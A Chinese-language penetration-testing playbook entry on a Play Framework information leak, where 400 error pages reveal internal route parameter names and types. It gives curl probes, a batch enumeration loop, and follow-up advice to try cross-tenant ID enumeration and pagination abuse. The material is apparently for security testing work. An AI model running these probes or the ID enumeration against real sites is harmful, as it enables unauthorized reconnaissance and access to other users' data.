# Play Framework 路由参数类型绑定失败 → 400 页回显内部参数名/类型

## 指纹

错误页为纯文本（无 HTML 模板、无堆栈），格式固定：

```
For request 'GET /auction/abc' [Cannot parse parameter server_id as Int: For input string: "abc"]
```

- `For request '<METHOD> <URI>'` —— 回显原始请求行（含 query）
- `Cannot parse parameter <内部参数名> as <类型>` —— 泄露 route 文件里的参数名与目标 Java 类型（Int / Long / UUID / Boolean ...）
- `For input string: "<原值>"` —— 回显你传进去的值

## 前置

- 目标为 Play Framework 应用（Java/Scala）
- HTTPS/HTTP 可达，**无需账号、Cookie、Token、会话**
- 本机有 TUN / fake-IP / 全局代理时：curl 加 `--noproxy '*'`；DNS 被劫持时先 DoH 取真实 A 再 `--resolve`

## 请求 / 命令

### 1) 路径参数探测

```bash
curl -s -k --noproxy '*' -D - "https://<TARGET>/auction/abc"
```

期望：

```
HTTP/1.1 400 Bad Request
...
For request 'GET /auction/abc' [Cannot parse parameter server_id as Int: For input string: "abc"]
```

### 2) query 参数探测

```bash
curl -s -k --noproxy '*' -D - "https://<TARGET>/ratings/dps?page=abc"
```

期望：

```
HTTP/1.1 400 Bad Request
For request 'GET /ratings/dps?page=abc' [Cannot parse parameter page as Int: For input string: "abc"]
```

### 3) 阴性对照（必做）

```bash
curl -s -k --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  "https://<TARGET>/account/log?page=abc"
# 期望 200 —— 该路由不消费 page，说明报错只来自路由绑定阶段，不是统一错误拦截
```

### 4) 批量探测（伪代码）

```bash
# paths.txt 一行一个站内路径，取最后一个 segment 替换成 abc
while read p; do
  pre=$(echo "$p" | sed 's#/[^/]*$##')
  base=$(echo "$p" | awk -F/ '{print $NF}')
  code=$(curl -s -k --noproxy '*' -o /tmp/r.txt -w '%{http_code}' "https://<TARGET>/$pre/abc")
  if [ "$code" = "400" ] && grep -q 'Cannot parse parameter' /tmp/r.txt; then
    echo "HIT $pre  ->  $(grep -o 'Cannot parse parameter.*' /tmp/r.txt | head -1)"
  fi
done < paths.txt
```

## 判据

| 现象 | 结论 |
|---|---|
| 400 + `Cannot parse parameter X as Int` | 命中：路由消费参数 X，类型 Int |
| 400 + `Cannot parse parameter X as UUID/Long/...` | 命中：参数名 + 类型均拿到 |
| 200 / 302 / 业务 JSON | 该路由不消费此参数，换个名字或换个路由 |
| 400 但 body 无 `Cannot parse parameter` | 不是路由绑定错误（WAF/自定义错误页），需钉源站复测 |

同一路由可换多个类型探针：`abc`（Int/UUID 失败）、`-1`、`9999999999999999999`（Long 溢出）、`true`（Boolean）。不同失败消息能进一步区分类型宽度。

## 拿到字典后怎么用

- **Int/Long 参数** → 边界值、负数、极大值、排序/分页注入（`sort`/`order` 类参数常在此类路由上）
- **server_id / tenant_id / user_id 类名** → 优先试越权遍历（+1/-1 枚举，看是否跨租户返回数据）
- **页码/偏移类** → 试超范围、负偏移导致的异常分页或全量拉取
- 参数名本身可回喂给参数名 oracle 工具（如 KB 50 / KB 361 思路）做交叉验证

## 失败常见原因

1. 目标不是 Play：错误页是 HTML / 有堆栈 / 语言不符
2. 参数是 String 类型：永远绑定成功，不会报错
3. 参数有默认值或是 `Option[Int]`：缺省与畸形都不报错 → 改试路径段位置
4. 前置 CDN/WAF 重写 400 页面 → `--resolve` 钉真实源站 IP 后重测
5. 本机 DNS 泛解析/fake-IP 导致打到假站 → DoH 取真实 A + `--resolve` + `--noproxy '*'`
6. 请求被 301 到 https 或尾斜杠重定向，未真正到达路由 → 用 `-L` 前先 `-D -` 看 Location

## 危害边界

只泄露：原始请求行、内部参数名、目标 Java 类型、你传入的值。
不泄露：异常堆栈、类名、文件路径、配置、源码。
→ 按 info-leak / low 处理；它的价值是**降低后续参数级测试的盲目性**，不是直接拿数据。